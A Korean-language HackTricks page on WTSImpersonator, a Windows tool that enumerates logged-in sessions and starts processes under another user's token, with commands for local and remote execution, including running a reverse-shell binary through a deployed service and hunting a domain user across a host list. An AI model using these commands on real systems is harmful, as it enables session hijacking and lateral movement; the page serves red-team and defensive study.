# <span class="translation-source-anchor" id="wts-impersonator"></span>WTS 사칭 도구

{{#include ../../banners/hacktricks-training.md}}

Omri Baso가 만든 **WTSImpersonator**는 `\\pipe\LSM_API_service` RPC 명명된 파이프를 통해 노출되는 Windows Terminal Services API를 사용하여 로그인한 세션을 열거하고 선택한 사용자의 토큰으로 프로세스를 시작합니다. 로컬 열거 및 실행은 물론 원격 서비스 기반 워크플로도 지원합니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="core-functionality"></span>핵심 기능

로컬 실행 흐름은 다음 API 시퀀스를 사용합니다.<sup>[[1]](#references)[[2]](#references)</sup>

```text
WTSEnumerateSessionsA → WTSQuerySessionInformationA → WTSQueryUserToken → CreateProcessAsUserW
```

## <span class="translation-source-anchor" id="modules-and-usage"></span>모듈 및 사용법

- **사용자 열거:** 이 도구는 로컬 또는 원격 호스트의 세션을 열거할 수 있습니다.

  - Locally:
    ```bash
    .\WTSImpersonator.exe -m enum
    ```
  - 원격 호스트를 지정하려면 IP 주소나 호스트 이름을 입력합니다:
    ```bash
    .\WTSImpersonator.exe -m enum -s 192.168.40.131
    ```

- **명령 실행:** `exec` 및 `exec-remote` 모듈을 사용하려면 서비스 컨텍스트가 필요합니다. Microsoft 문서에 따르면 `WTSQueryUserToken`을 호출하려면 호출자가 `SE_TCB_NAME` 권한을 가진 `LocalSystem`으로 실행되어야 합니다.<sup>[[2]](#references)</sup>

  - 로컬 명령 실행:
    ```bash
    .\WTSImpersonator.exe -m exec -s 3 -c C:\Windows\System32\cmd.exe
    ```
  - 테스트를 위해 PsExec으로 `LocalSystem` 명령 프롬프트를 시작할 수 있습니다:
    ```bash
    .\PsExec64.exe -accepteula -s cmd.exe
    ```

- **원격 명령 실행:** 원격 모드는 PsExec과 유사한 워크플로로 대상에 서비스를 생성하므로 해당 서비스를 설치하고 시작할 권한이 필요합니다.<sup>[[1]](#references)</sup>

  - Example:
    ```bash
    .\WTSImpersonator.exe -m exec-remote -s 192.168.40.129 -c .\SimpleReverseShellExample.exe -sp .\WTSService.exe -id 2
    ```

- **사용자 헌팅:** `user-hunter` 모듈은 호스트 목록에서 지정된 사용자의 세션을 검색하고 해당 컨텍스트에서 제공된 프로그램을 실행하려고 시도합니다.<sup>[[1]](#references)</sup>
  - 사용 예:
    ```bash
    .\WTSImpersonator.exe -m user-hunter -uh DOMAIN/USER -ipl .\IPsList.txt -c .\ExeToExecute.exe -sp .\WTServiceBinary.exe
    ```

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [OmriBaso/WTSImpersonator](https://github.com/OmriBaso/WTSImpersonator)
- [2] [Microsoft: `WTSQueryUserToken` 함수](https://learn.microsoft.com/en-us/windows/win32/api/wtsapi32/nf-wtsapi32-wtsqueryusertoken)

{{#include ../../banners/hacktricks-training.md}}
